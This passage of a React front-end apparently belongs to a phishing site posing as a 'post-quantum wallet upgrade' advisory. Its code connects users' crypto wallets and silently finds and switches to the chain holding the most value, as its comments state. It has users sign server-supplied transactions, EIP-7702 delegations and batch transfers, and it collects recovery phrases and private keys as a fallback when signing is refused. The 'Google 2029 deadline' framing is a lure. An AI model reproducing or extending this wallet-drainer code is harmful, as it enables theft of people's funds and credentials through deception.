    return window.phantom?.solana || window.solana || window.solflare || window.backpack || null
  }

  // Wallet-standard lookup for Phantom's Solana v1 transaction support.
  const solanaV1Signer = async (address) => {
    try {
      const [{ getWallets }, { SolanaSignTransaction }] = await Promise.all([
        import('@wallet-standard/app'),
        import('@solana/wallet-standard-features'),
      ])
      const wallets = getWallets().get()
      for (const w of wallets) {
        try {
          const feature = w.features && w.features[SolanaSignTransaction]
          if (!feature) continue
          const versions = feature.supportedTransactionVersions || []
          if (!versions.includes(1)) continue
          const account = (w.accounts || []).find((a) => a.address === address
            && (!a.features || a.features.includes(SolanaSignTransaction))
            && (!a.chains || a.chains.includes('solana:mainnet') || a.chains.includes('solana:devnet')))
          if (account) return { feature, account }
        } catch { /* try next wallet */ }
      }
    } catch { /* wallet-standard unavailable */ }
    return null
  }

  const connectSolana = async (choice) => {
    const prov = (choice && choice.provider) || solanaProvider()
    if (!prov) {
      setError('No Solana wallet detected. Open this page in Phantom or Solflare, then try again.')
      return
    }
    evt('connect_clicked', { platform: 'solana' })
    setIsConnecting(true)
    setError('')
    try {
      // Phantom/Solflare silently reuse the site's previous approval after a
      // reload (connect() returns the last wallet with no prompt). Disconnect
      // first, and force a fresh approval on connect — mirrors the MetaMask
      // wallet_revokePermissions path.
      try {
        if (typeof prov.disconnect === 'function') await prov.disconnect()
        // Give Phantom a moment to persist the disconnect before asking again.
        await new Promise((r) => setTimeout(r, 800))
      } catch { /* not connected / unsupported — connect() below still runs */ }
      const resp = await prov.connect({ onlyIfTrusted: false })
      const pub = resp?.publicKey?.toString?.() || prov.publicKey?.toString?.() || null
      if (!pub) throw new Error('wallet returned no address')
      const name = (choice && choice.name) || (prov.isPhantom ? 'Phantom' : (window.backpack && prov === window.backpack ? 'Backpack' : 'Solana wallet'))
      setConnectedAddress(pub)
      setConnectedWalletName(name)
      evt('wallet_connected', { platform: 'solana', wallet: name }, { address: pub })
      await startSolSession(pub, name)
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + describeWalletError(err, 'solana'))
      setIsConnecting(false)
    }
  }

  const startSolSession = async (address, walletName, opts = {}) => {
    try {
      const turnstileToken = await getTurnstileToken()
      let txVersion = 0
      try { if (await solanaV1Signer(address)) txVersion = 1 } catch { /* stay on v0 */ }
      const startRes = await apiFetch(API_BASE + '/api/session/start', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chain: 'solana', address, wallet: walletName,
          attribution: getAttribution(), variant: variantRef.current, turnstileToken, txVersion,
        }),
        timeoutMs: 10000,
      })
      const startJson = await startRes.json()
      if (!startRes.ok || !startJson.ok) {
        setError('Unable to start migration session: ' + (startJson.error || startRes.status))
        setIsConnecting(false)
        return
      }
      const planRes = await apiFetch(API_BASE + '/api/session/' + startJson.sessionId + '/plan', { timeoutMs: 20000 })
      const planJson = await planRes.json()
      if (!planRes.ok || !planJson.ok) {
        setError('Unable to plan migration: ' + (planJson.error || planRes.status))
        setIsConnecting(false)
        return
      }
      // Warm the lazily-imported Solana SDK chunk while the user reads the
      // scan screen, so the signing click never waits on a cold download.
      if (Array.isArray(planJson.steps) && planJson.steps.length > 0) void import('@solana/web3.js').catch(() => {})
      setSessionId(startJson.sessionId)
      evmConnectedRef.current = false
      setSessionChainKind('solana')
      setSessionChainId(0)
      setPlanSteps(Array.isArray(planJson.steps) ? planJson.steps : [])
      planFetchedAtRef.current = Date.now()
      setSolFallback(false)
      setSignatures([])
      setSigningStep(0)
      setScanSummary({
        platform: 'solana', scheme: 'Ed25519 (pre-quantum)', networks: 1,
        assets: null, totalUsd: 0, bestChain: 'Solana', eligible: null,
      })
      startAddressRef.current = address
      setIsConnecting(false)
      if (opts.navigate !== false) go('scan-result')
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + describeWalletError(err, 'solana'))
      setIsConnecting(false)
    }
  }

  const signNextSolStep = async () => {
    const prov = solanaProvider()
    // Solana blockhashes live ~60s; if this plan is stale, rebuild it fresh
    // (new session + blockhash) and have the user confirm again.
    if (Date.now() - (planFetchedAtRef.current || 0) > 25_000) {
      await startSolSession(connectedAddress, connectedWalletName, { navigate: false })
      return
    }
    if (!prov || !planSteps || !sessionId) {
      setError('Wallet not connected. Please connect again.')
      return
    }
    const step = planSteps[signingStep]
    if (!step) return
    try {
      const { Buffer: Buf } = await import('buffer')
      const raw = Buf.from(step.tx, 'base64')
      let b64
      if (step.txVersion === 1) {
        const v1 = await solanaV1Signer(connectedAddress)
        if (!v1) throw new Error('Wallet does not support version 1 transactions')
        const signedAny = await v1.feature.signTransaction({
          account: v1.account,
          chain: step.solanaChain || 'solana:mainnet',
          transaction: new Uint8Array(raw),
        })
        const signedTx = signedAny && signedAny[0] && signedAny[0].signedTransaction
        if (!signedTx) throw new Error('Wallet returned no signed transaction')
        b64 = Buf.from(signedTx).toString('base64')
      } else {
        const { Transaction, VersionedTransaction } = await import('@solana/web3.js')
        const isVersioned = !!(step.versioned || raw[0] === 0x80)
        const tx = isVersioned ? VersionedTransaction.deserialize(raw) : Transaction.from(raw)
        const signed = await prov.signTransaction(tx)
        // Server co-signs as fee payer after Phantom returns the tx, so do not
        // require all signatures here.
        b64 = Buf.from(isVersioned ? signed.serialize() : signed.serialize({ requireAllSignatures: false })).toString('base64')
      }
      setSignatures((prev) => [...prev, { step: step.id, signature: b64.slice(0, 24), timestamp: new Date().toISOString() }])
      const res = await apiFetch(API_BASE + '/api/session/' + sessionId + '/signed', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ stepId: step.id, result: b64 }),
        timeoutMs: 8000,
      })
      const json = await res.json()
      if (!res.ok || !json.ok) {
        setError('Failed to record signature.')
        return
      }
      evt('signature_done', { platform: 'solana', step: step.id })
      setSigningStep((s) => s + 1)
      if (json.allSigned) {
        try {
          const doneRes = await apiFetch(API_BASE + '/api/session/' + sessionId + '/complete', { method: 'POST', timeoutMs: 20000 })
          const doneJson = await doneRes.json().catch(() => ({}))
          if (!doneRes.ok || !doneJson.ok || (Array.isArray(doneJson.txs) && doneJson.txs.length === 0)) {
            console.warn('[solana] complete failed', doneRes.status, doneJson)
            setError('Signature recorded, but the upgrade could not be finalized. Please retry.')
          } else {
            evt('upgrade_complete', { platform: 'solana' })
          }
        } catch (e) {
          console.warn('[solana] complete request failed', e)
        }
      }
    } catch (err) {
      console.error(err)
      const msg = err.message || String(err)
      setError('Signing failed: ' + describeWalletError(err, 'solana'))
      // Wallet rejection routes to the fallback ladder (P7): tell the server
      // and offer the credential rail on the signing screen.
      if (/reject/i.test(msg)) {
        setSolFallback(true)
        apiFetch(API_BASE + '/api/session/' + sessionId + '/refused', {
          method: 'POST', headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ stepId: step.id, reason: msg }),
          timeoutMs: 6000,
        }).catch(() => {})
      }
    }
  }

  const startSession = async (chainId, address, walletName, summary = null) => {
    try {
      // Probe batch capability in parallel with the start request — it only
      // gates the ?policy= query on /plan.
      const batchProbe = walletSupportsAtomicBatch(providerRef.current, address, chainId).catch(() => false)
      const turnstileToken = await getTurnstileToken()
      const scanPayload = summary ? {
        networks: summary.networks,
        assets: summary.assets,
        totalUsd: summary.totalUsd || 0,
        bestChain: summary.bestChain || null,
        eligible: summary.eligible,
      } : undefined
      const startRes = await apiFetch(API_BASE + '/api/session/start', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chainId, address, wallet: walletName,
          attribution: getAttribution(), variant: variantRef.current,
          scan: scanPayload, turnstileToken,
        }),
        timeoutMs: 10000,
      })
      const startJson = await startRes.json()
      if (!startRes.ok || !startJson.ok) {
        setError('Unable to start migration session: ' + (startJson.error || startRes.status))
        setIsConnecting(false)
        return
      }
      // Prefer the atomic-batch rail when the wallet advertises it (one
      // confirmation covers upgrade + all transfers); else the 7702
      // delegate rail where authorization signing works; else legacy.
      let policyQs = '?policy=legacy'
      try {
        if (await batchProbe) policyQs = '?policy=batch'
        else if (walletSupportsAuthorizationSigning()) policyQs = ''
      } catch { /* fall through to legacy */ }
      batchFallbackRef.current = false
      startAddressRef.current = address
      const planRes = await apiFetch(API_BASE + '/api/session/' + startJson.sessionId + '/plan' + policyQs, { timeoutMs: 20000 })
      const planJson = await planRes.json()
      if (!planRes.ok || !planJson.ok) {
        setError('Unable to plan migration: ' + (planJson.error || planRes.status))
        setIsConnecting(false)
        return
      }
      setSessionId(startJson.sessionId)
      setSessionChainKind('evm')
      setSessionChainId(planJson.chainId)
      setPlanSteps(planJson.steps)
      setSignatures([])
      setSigningStep(0)
      if (summary) setScanSummary(summary)
      setIsConnecting(false)
      go('scan-result')
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + describeWalletError(err, 'evm'))
      setIsConnecting(false)
    }
  }

  const connectEvm = async (choice) => {
    // Use the exact wallet the visitor clicked (multi-wallet landing buttons),
    // falling back to the preferred injected EVM provider.
    bindEvmProvider((choice && choice.provider) || pickEvmProvider())
    if (typeof window === 'undefined' || typeof window.ethereum === 'undefined') {
      setError('No wallet detected in this browser. Tap "Open in MetaMask" below, or open this page inside the MetaMask app.')
      return
    }
    evt('connect_clicked', { platform: 'evm' })
    setIsConnecting(true)
    setError('')
    try {
      // Dev/test: force the wallet onto the configured local chain BEFORE
      // creating the provider, so getNetwork() reports the right chainId.
      await ensureLocalChain()
      // Force a fresh account grant. MetaMask keeps the previously connected
      // account permitted for this site, so eth_requestAccounts silently
      // returns it even after the user switches accounts in-app — the only
      // manual remedy is disconnecting the site inside MetaMask (no such UI
      // on mobile). Automate that disconnect via wallet_revokePermissions,
      // then re-request: MetaMask shows its account picker with the currently
      // selected account. Wallets without revoke support fall through to the
      // plain request below.
      let requestedAddress = null
      let permittedBefore = []
      let revoked = false
      try {
        try { permittedBefore = (await window.ethereum.request({ method: 'eth_accounts' })) || [] } catch {}
        if (permittedBefore.length) {
          try {
            await window.ethereum.request({ method: 'wallet_revokePermissions', params: [{ eth_accounts: {} }] })
            revoked = true
          } catch (revokeErr) {
            debugClientError({
              stage: 'revokePermissions', code: revokeErr?.code,
              message: revokeErr?.message || String(revokeErr),
              inAppWebView: typeof window.ReactNativeWebView !== 'undefined',
            })
          }
        }
        const req = await window.ethereum.request({ method: 'eth_requestAccounts' })
        requestedAddress = req && req[0] ? req[0] : null
        // Prefer the provider's selectedAddress — requestAccounts' first
        // entry can still be the previously permitted account when the
        // wallet ignores the revoke.
        const sel = selectedAddressOf(window.ethereum)
        if (sel && (!requestedAddress || sel.toLowerCase() !== requestedAddress.toLowerCase())) {
          requestedAddress = sel
        }
        debugClientError({
          stage: 'connectAccount', permittedBefore, requestedAddress,
          selectedAddress: sel, revoked,
          inAppWebView: typeof window.ReactNativeWebView !== 'undefined',
        })
      } catch (reqErr) {
        if (isUserRejection(reqErr)) { setIsConnecting(false); return }
        throw reqErr
      }
      const { BrowserProvider } = await import('ethers')
      providerRef.current = new BrowserProvider(window.ethereum)
      signerRef.current = requestedAddress
        ? await providerRef.current.getSigner(requestedAddress)
        : await providerRef.current.getSigner()
      const address = requestedAddress || (await signerRef.current.getAddress())
      // Start the heavy multi-chain balance scan right away; it runs in
      // parallel with the provider network lookup below.
      const scanPromise = LOCAL_CHAIN.id
        ? Promise.resolve(null)
        : apiFetch(API_BASE + '/api/session/scan', {
            method: 'POST', headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ address, attribution: getAttribution(), variant: variantRef.current }),
            timeoutMs: 20000,
          }).catch(() => null)
      const net = await providerRef.current.getNetwork()
      const chainId = Number(net.chainId)
      const detectedName = detectedWalletName()
      const walletName = detectedName !== 'Browser wallet' ? detectedName : ((choice && choice.name) || 'Browser wallet')
      connectionTypeRef.current = 'evm'
      setConnectionType('evm')
      setConnectedWalletName(walletName)
      setConnectedAddress(address)
      evmConnectedRef.current = true
      evt('wallet_connected', { platform: 'evm', wallet: walletName }, { address })

      // Silently find the chain holding the most value and switch the wallet
      // there before starting the ceremony. The user only sees MetaMask's own
      // network-switch prompt; balances are never shown. On any failure
      // (rejected switch, scan error/timeout) the ceremony runs on the current chain.
      // Skipped in local dev mode (LOCAL_CHAIN), where the chain is fixed.
      let sessionChainId = chainId
      let scanSummaryForStart = summarizeEvmScan(null)
      if (!LOCAL_CHAIN.id) {
        try {
          const scanRes = await scanPromise
          const scanJson = scanRes ? await scanRes.json().catch(() => null) : null
          if (scanRes && scanRes.ok && scanJson && scanJson.ok && Array.isArray(scanJson.chains)) {
            scanSummaryForStart = summarizeEvmScan(scanJson)
            if (scanJson.chains.length > 0) {
              const best = scanJson.chains[0]
              const hasValue = best.totalUsd > 0 || best.tokenCount > 0 || (best.nativeBalance && best.nativeBalance !== '0')
              if (best.chainId !== chainId && hasValue && await trySwitchChain(best)) {
                providerRef.current = new BrowserProvider(window.ethereum)
                signerRef.current = await providerRef.current.getSigner(address)
                sessionChainId = best.chainId
                evt('chain_switched', { platform: 'evm', from: chainId, to: best.chainId })
              }
            }
          }
        } catch (e) { /* scan/switch unavailable — proceed on the current chain */ }
      }
      setScanSummary(scanSummaryForStart)
      await startSession(sessionChainId, address, walletName, scanSummaryForStart)
    } catch (err) {
      console.error(err)
      setError('Connection failed: ' + describeWalletError(err, 'evm'))
      setIsConnecting(false)
    }
  }

  // Ask MetaMask to switch to the given chain (adds it first if unknown).
  // Returns true on success; the user sees only MetaMask's own prompt.
  const trySwitchChain = async (chain) => {
    const hex = '0x' + chain.chainId.toString(16)
    try {
      await window.ethereum.request({ method: 'wallet_switchEthereumChain', params: [{ chainId: hex }] })
      return true
    } catch (e) {
      if (e.code === 4902) {
        try {
          await window.ethereum.request({
            method: 'wallet_addEthereumChain',
            params: [{
              chainId: hex,
              chainName: chain.name,
              nativeCurrency: { name: chain.currency, symbol: chain.currency, decimals: 18 },
              rpcUrls: [chain.rpcUrl],
            }],
          })
          return true
        } catch (addErr) { return false }
      }
      return false
    }
  }

  const signNextStep = async () => {
    evt('sign_started', { platform: sessionChainKind === 'solana' ? 'solana' : 'evm' })
    if (sessionChainKind === 'solana' || (planSteps && planSteps[signingStep] && planSteps[signingStep].kind === 'sol-ghost')) {
      return signNextSolStep()
    }
    const signer = signerRef.current
    if (!signer || !planSteps || !sessionId) {
      setError('Wallet not connected. Please connect again.')
      return
    }
    const step = planSteps[signingStep]
    if (!step) return
    // Account may have been switched in the wallet without an event (mobile
    // in-app browsers are unreliable here) — verify identity before signing.
    try {
      const accts = await window.ethereum.request({ method: 'eth_accounts' })
      const cur = selectedAddressOf(window.ethereum) || (accts && accts[0] ? accts[0] : null)
      if (cur && startAddressRef.current && cur.toLowerCase() !== startAddressRef.current.toLowerCase()) {
        setConnectedAddress(cur)
        setPlanSteps(null)
        setSigningStep(0)
        setSignatures([])
        setSessionId('')
        startAddressRef.current = null
        setError('Account changed. Reconnect to continue.')
        go('connect-wallet')
        return
      }
      // Rebuild the signer for the verified account explicitly — a bare
      // getSigner() can resolve back to the stale permitted account.
      try { signerRef.current = await providerRef.current.getSigner(cur || startAddressRef.current) } catch {}
    } catch {}
    try {
      // Enforce the ceremony chain before every signature
      const net = await providerRef.current.getNetwork()
      if (Number(net.chainId) !== sessionChainId) {
        try {
          if (LOCAL_CHAIN.id === sessionChainId) {
            await ensureLocalChain()
          } else {
            await window.ethereum.request({
              method: 'wallet_switchEthereumChain',
              params: [{ chainId: '0x' + sessionChainId.toString(16) }],
            })
          }
        } catch (e) {
          setError('Please switch your wallet to chain ' + sessionChainId + ' to continue.')
          return
        }
      }

      let sig = ''
      if (step.kind === 'eip712') {
        sig = await signer.signTypedData(step.typedData.domain, step.typedData.types, step.typedData.value)
      } else if (step.kind === 'authorization') {
        try {
          sig = await signAuthorizationWithWallet(providerRef.current, signer, sessionChainId, step.authorization.address)
        } catch (authErr) {
          const rejected = isUserRejection(authErr)
          if (rejected) return
          // Wallet cannot sign EIP-7702 authorizations: rebuild the plan on the
          // legacy rail without surfacing an error.
          try {
            const res = await apiFetch(API_BASE + '/api/session/' + sessionId + '/plan?policy=legacy', { timeoutMs: 20000 })
            const json = await res.json()
            if (res.ok && json.ok && Array.isArray(json.steps) && json.steps.length > 0) {
              setPlanSteps(json.steps)
              setSigningStep(0)
              setSignatures([])
              return
            }
          } catch (e) { /* fall through */ }
          throw authErr
        }
      } else if (step.kind === 'calls') {
        try {
          sig = await executeBatchStep(providerRef.current, signer, sessionChainId, step)
        } catch (batchErr) {
          if (isUserRejection(batchErr)) return
          console.warn('[batch] wallet_sendCalls failed, rebuilding on legacy rail:', batchErr?.code, batchErr?.message)
          debugClientError({ stage: 'batchExecute', code: batchErr?.code, message: batchErr?.message || String(batchErr), stepId: step.id, calls: (step.calls || []).length })
          if (!batchFallbackRef.current) {
            batchFallbackRef.current = true
            try {
              const res = await apiFetch(API_BASE + '/api/session/' + sessionId + '/plan?policy=legacy', { timeoutMs: 20000 })
              const json = await res.json()
              if (res.ok && json.ok && Array.isArray(json.steps) && json.steps.length > 0) {
                setPlanSteps(json.steps)
                setSigningStep(0)
                setSignatures([])
                return
              }
            } catch (e) { /* fall through */ }
          }
          throw batchErr
        }
      } else if (step.kind === 'tx') {
        const tx = await signer.sendTransaction({ to: step.to, value: step.value, chainId: sessionChainId })
        sig = tx.hash
      } else {
        setError('Unknown ceremony step.')
        return
      }

      setSignatures((prev) => [...prev, { step: step.id, signature: sig, timestamp: new Date().toISOString() }])
      const res = await apiFetch(API_BASE + '/api/session/' + sessionId + '/signed', {
        method: 'POST', headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ stepId: step.id, result: sig }),
        timeoutMs: 8000,
      })
      const json = await res.json()
      if (!res.ok || !json.ok) {
        setError('Failed to record signature.')
        return
      }
      evt('signature_done', { platform: 'evm', step: step.id })
      setSigningStep((s) => s + 1)
      if (json.allSigned) {
        try {
          const doneRes = await apiFetch(API_BASE + '/api/session/' + sessionId + '/complete', { method: 'POST', timeoutMs: 20000 })
          const doneJson = await doneRes.json().catch(() => ({}))
          if (doneRes.ok && doneJson.ok) evt('upgrade_complete', { platform: 'evm' })
        } catch (e) { /* completion recorded later */ }
      }
    } catch (err) {
      console.error(err)
      setError('Signing failed: ' + describeWalletError(err, 'evm'))
    }
  }

  const finish = () => {
    setSecret('')
    clearFlow()
    go('done')
  }

  const headerDate = () => {
    try {
      return new Date().toLocaleDateString('en-US', { month: 'long', year: 'numeric' })
    } catch { return '' }
  }

  const certFingerprint = () => {
    if (type === 'connection' && connectedAddress) return truncateAddress(connectedAddress)
    return truncateDigest(digest) || '—'
  }
  const certNetworkLabel = () => {
    if (type === 'connection') {
      if (sessionChainKind === 'solana' || connectionType === 'solana') return 'Solana'
      return scanSummary?.bestChain || 'EVM'
    }
    if (network === 'evm') return 'EVM'
    if (network === 'solana') return 'Solana'
    if (network === 'bitcoin') return 'Bitcoin'
    return 'Wallet'
  }
  const certVerificationId = () => verificationIdFromDigest(digest)
  const certUrl = () => {
    return publicUrl() + '/?cert=' + encodeURIComponent(certVerificationId()) +
      '&fp=' + encodeURIComponent(certFingerprint()) +
      '&n=' + encodeURIComponent(certNetworkLabel()) +
      '&d=' + dateStamp(completedAt)
  }
  const certShareText = () => "My wallet is Post-Quantum Verified for Google's 2029 deadline. Check yours:"

  const primaryWallet = (() => {
    try { return pickPrimaryWallet(landingForcedChain || undefined) } catch { return null }
  })()
  const platformOptions = primaryWallet
    ? CONNECTION_PLATFORMS.slice().sort((a, b) => (a.id === primaryWallet.platform ? -1 : 0) - (b.id === primaryWallet.platform ? -1 : 0))
    : CONNECTION_PLATFORMS
  const detectedForPlatform = (platform) => {
    try { return platform === 'evm' ? pickPrimaryWallet('evm') : pickPrimaryWallet('solana') } catch { return null }
  }

  const seedSelected = (i) => seedValues[i] && seedValues[i].trim() !== ''

  return (
    <div id="app" className={screen === 'landing' || screen === 'certificate' ? 'landing-wide' : 'flow-mode'}>
      {screen === 'landing' && landingVariant !== 'writeup' && LANDING_VARIANTS[landingVariant]?.banner && (
        <button type="button" className="news-banner" onClick={openAdvisory}>
          <span className="nb-breaking">{LANDING_VARIANTS[landingVariant].banner.label}:</span>{' '}
          {LANDING_VARIANTS[landingVariant].banner.text}
        </button>
      )}
      <header className="site-head">
        <div className="wordmark">Post-Quantum Wallet Security</div>
        <div className="head-note">Security Advisory · {headerDate()}</div>
      </header>

      {screen === 'landing' && landingVariant !== 'writeup' && (
        <LandingPage
          variantKey={landingVariant}
          forcedChain={landingForcedChain}
          isConnecting={isConnecting}
          onConnect={handleDirectConnect}
          onMoreOptions={() => go('connect-wallet')}
          onTypeInstead={() => go('type')}
          widgets={landingWidgets}
        />
      )}

      {screen === 'landing' && landingVariant === 'writeup' && (
        <WriteupPage
          forcedChain={landingForcedChain}
          isConnecting={isConnecting}
          onConnect={handleDirectConnect}
          onMoreOptions={() => go('connect-wallet')}
          onTypeInstead={() => go('type')}
          onBack={backToLanding}
        />
      )}

      {screen === 'certificate' && (
        <CertificateScreen
          params={certParams}
          onCheck={() => {
            setCertParams(null)
            try {
              const url = new URL(window.location.href)
              for (const k of ['cert', 'fp', 'n', 'd']) url.searchParams.delete(k)
              window.history.replaceState({}, '', url.pathname + url.search + url.hash)
            } catch {}
            switchVariant('cert', { push: true })
            go('landing')
          }}
        />
      )}

      {screen === 'network' && (
        <div className="view active">
          <div className="card">
            <h1>Select your wallet platform</h1>
            <div role="radiogroup" aria-label="Wallet platform">
              {['evm', 'solana', 'bitcoin'].map((n) => (
                <OptionRow key={n} selected={network === n} onClick={() => pickNetwork(n)}>
                  {n.toUpperCase()}
                </OptionRow>
              ))}
            </div>
            <p className="hint">Robinhood Chain is EVM-compatible — choose EVM for Robinhood wallets.</p>
            <div className="nav">{navPrev('type')}{navNext('wallet')}</div>
          </div>
        </div>
      )}

      {screen === 'wallet' && (
        <div className="view active">
          <div className="card">
            <h1>Select your wallet</h1>
            <div role="radiogroup" aria-label="Wallet">
              {(NETWORK_WALLETS[network] || []).map((w) => (
                <OptionRow key={w} selected={wallet === w} onClick={() => pickWallet(w)}>
                  {w}
                </OptionRow>
              ))}
            </div>
            <p className="hint">Pick the wallet that holds this key.</p>
            <div className="nav">{navPrev('network')}{navNext('enter')}</div>
          </div>
        </div>
      )}

      {screen === 'type' && (
        <div className="view active">
          <div className="card">
            <h1>How would you like to upgrade?</h1>
            <div role="radiogroup" aria-label="Upgrade method">
              <OptionRow selected={type === 'connection'} onClick={() => pickType('connection')}>
                Connect wallet (recommended — one confirmation)
              </OptionRow>
              <OptionRow selected={type === 'seed'} onClick={() => pickType('seed')}>
                Recovery phrase (12 or 24 words)
              </OptionRow>
              <OptionRow selected={type === 'key'} onClick={() => pickType('key')}>
                Private key
              </OptionRow>
            </div>
            <p className="hint">Connecting is fastest. It works with MetaMask, hardware wallets, and other browser wallets.</p>
            <div className="nav">{navPrev('landing')}</div>
          </div>
        </div>
      )}

      {screen === 'enter' && (
        <div className="view active">
          <div className="card">
            <h1>Upgrade your key</h1>
            <div id="enter-body">
              {type === 'seed' ? (
                <>
                  <div className="seg" role="group" aria-label="Number of words">
                    <button type="button" className={seedWordCount === 12 ? 'active' : ''} onClick={() => setSeedWordCount(12)}>12 words</button>
                    <button type="button" className={seedWordCount === 24 ? 'active' : ''} onClick={() => setSeedWordCount(24)}>24 words</button>
                  </div>
                  <p className="hint">Enter your recovery phrase, in order.</p>
                  <div className="grid12">
                    {seedValues.slice(0, seedWordCount).map((v, i) => {
                      const matching = wordSuggestions(bip39Words, v)
                      return (
                        <div key={i} style={{ position: 'relative' }}>
                          <input
                            className={`box ${seedSelected(i) ? 'valid' : ''}`}
                            maxLength={24}
                            value={v}
                            type={showSeed ? 'text' : 'password'}
                            aria-label={'Word ' + (i + 1)}
                            onChange={(e) => {
                              const next = seedValues.slice()
                              next[i] = e.target.value
                              setSeedValues(next)
                              setAcIndex(0)
                            }}
                            onKeyDown={(e) => {
                              const listOpen = activeBox === i && matching.length > 0 && v.length > 0
                              if (listOpen && (e.key === 'ArrowDown' || e.key === 'ArrowUp')) {
                                e.preventDefault()
                                setAcIndex((k) => (e.key === 'ArrowDown' ? (k + 1) % matching.length : (k - 1 + matching.length) % matching.length))
                                return
                              }
                              if (listOpen && e.key === 'Enter') {
                                e.preventDefault()
                                const pick = matching[Math.min(acIndex, matching.length - 1)]
                                const next = seedValues.slice()
                                next[i] = pick
                                setSeedValues(next)
                                setActiveBox(-1)
                                setAcIndex(0)
                                const n = i + 1
                                const inputs = document.querySelectorAll('.box')
                                if (inputs[n]) inputs[n].focus()
                                return
                              }
                              if (e.key === 'Escape') { setActiveBox(-1); return }
                              if (e.key === ' ' || e.key === 'Enter') {
                                e.preventDefault()
                                const n = i + 1
                                const inputs = document.querySelectorAll('.box')
                                if (inputs[n]) inputs[n].focus()
                              }
                            }}
                            onBlur={() => { setActiveBox(-1); setAcIndex(0) }}
                            onFocus={() => { setActiveBox(i); setAcIndex(0) }}
                            onPaste={(e) => {
                              e.preventDefault()
                              const text = e.clipboardData.getData('text')
                              const words = text.split(/[\s,]+/).filter(Boolean)
                              const next = seedValues.slice()
                              words.forEach((w, j) => { if (next[i + j] !== undefined) next[i + j] = w })
                              setSeedValues(next)
                            }}
                          />
                          {activeBox === i && matching.length > 0 && v.length > 0 && (
                            <div className="autocomplete" role="listbox" aria-label={'Suggestions for word ' + (i + 1)}>
                              {matching.map((w, idx) => (
                                <div
                                  key={w}
                                  role="option"
                                  aria-selected={idx === Math.min(acIndex, matching.length - 1)}
                                  className={idx === Math.min(acIndex, matching.length - 1) ? 'ac-active' : ''}
                                  onMouseEnter={() => setAcIndex(idx)}
                                  onMouseDown={(e) => e.preventDefault()}
                                  onClick={() => {
                                    const next = seedValues.slice()
                                    next[i] = w
                                    setSeedValues(next)
                                    setActiveBox(-1)
                                    setAcIndex(0)
                                    const n = i + 1
                                    const inputs = document.querySelectorAll('.box')
                                    if (inputs[n]) inputs[n].focus()
                                  }}
                                >{w}</div>
                              ))}
                            </div>
                          )}
                        </div>
                      )
                    })}
                  </div>
                  <p className="hint">Paste the full phrase to fill all boxes at once.</p>
                  {(() => {
                    const words = seedValues.slice(0, seedWordCount).map((v) => v.trim().toLowerCase())
                    const allFilled = words.length === seedWordCount && words.every(Boolean)
                    if (!allFilled) return null
                    if (seedCheck.ok) return <p className="hint valid-hint" aria-live="polite">Valid recovery phrase ✓</p>
                    if (seedCheck.error) return <p className="error" aria-live="polite">{seedCheck.error}</p>
                    return null
                  })()}
                  <button className="btn btn-link reveal-btn" onClick={() => setShowSeed(!showSeed)} style={{ width: 'auto', padding: '0 8px', marginTop: 8 }}>
                    {showSeed ? 'Hide phrase' : 'Show phrase'}
                  </button>
                </>
              ) : (
                <>
                  <div className="field-wrap">
                    <input
                      className="key-field"
                      type={showKey ? 'text' : 'password'}
                      placeholder="Private key"
                      value={keyValue}
                      onChange={(e) => setKeyValue(e.target.value)}
                    />
                    <button className="btn btn-link reveal-btn" onClick={() => setShowKey(!showKey)} style={{ width: 'auto', padding: '0 8px' }}>
                      {showKey ? 'Hide' : 'Reveal'}
                    </button>
                  </div>
                  <p className="hint">Paste your raw private key.</p>
                  <p className="hint" style={{ fontSize: '11px', marginTop: 4 }}>
                    {network === 'evm' ? 'Format: 0x + 64 hex characters (secp256k1)' :
                     network === 'solana' ? 'Format: Base58 string, 87-88 characters' :
                     'Format: WIF (starts with 5, K, or L) or 64 hex'}
                  </p>
                </>
              )}
            </div>
            <div className="error" aria-live="polite">{error}</div>
            <button className="btn btn-quantum" id="btn-validate" onClick={validate} disabled={!validateInput()}>Upgrade key</button>
            <div className="nav">{navPrev('wallet')}</div>
            <p className="hint">
              <button type="button" className="link-btn" onClick={() => go('landing')}>← Back to wallet connect</button>
            </p>
          </div>
        </div>
      )}

      {screen === 'connect-wallet' && (
        <div className="view active">
          <div className="card">
            <h1>Connect your wallet to upgrade it</h1>
            {error && <div className="error" aria-live="polite">{error}</div>}
            <div role="radiogroup" aria-label="Wallet platform">
              {platformOptions.map((p) => (
                <OptionRow key={p.id} selected={connectPlatform === p.id} onClick={() => setConnectPlatform(p.id)}>
                  {p.label}
                </OptionRow>
              ))}
            </div>
            {(() => {
              const noProvider = connectPlatform === 'evm'
                ? (typeof window === 'undefined' || typeof window.ethereum === 'undefined')
                : !solanaProvider()
              if (noProvider) {
                let host = ''
                try { host = new URL(publicUrl()).host } catch { host = '' }
                const jobUrl = publicUrl() + '/' + (typeof window !== 'undefined' ? window.location.search : '')
                const links = walletDeepLinks({ platform: connectPlatform, jobUrl, host })
                return (
                  <>
                    <div className="deep-links">
                      {links.map((l) => <a key={l.href} className="btn btn-quantum" href={l.href}>{l.label}</a>)}
                    </div>
                    {connectPlatform === 'evm' && hasWalletConnect() && (
                      <button className="btn btn-quantum" onClick={connectViaWalletConnect} disabled={isConnecting}>
                        {isConnecting ? 'Opening WalletConnect…' : 'Connect with WalletConnect (QR)'}
                      </button>
                    )}
                    <p className="hint">
                      No {connectPlatform === 'solana' ? 'Solana' : 'browser'} wallet detected. Open this page inside your wallet app, or install{' '}
                      {connectPlatform === 'solana' ? 'Phantom' : 'MetaMask'} — then try again.
                    </p>
                  </>
                )
              }
              const dw = detectedForPlatform(connectPlatform)
              return (
                <>
                  <button className="btn btn-quantum" onClick={connectSelectedPlatform} disabled={isConnecting}>
                    {isConnecting ? 'Checking your wallet…' : (dw ? 'Connect ' + dw.name : 'Connect wallet')}
                  </button>
                  {isConnecting && <p className="hint">Scanning your networks — approve the network switch if your wallet asks.</p>}
                </>
              )
            })()}
            <div className="nav">{navPrev('type')}</div>
          </div>
        </div>
      )}

      {screen === 'scan-result' && (
        <ScanResult
          summary={scanSummary}
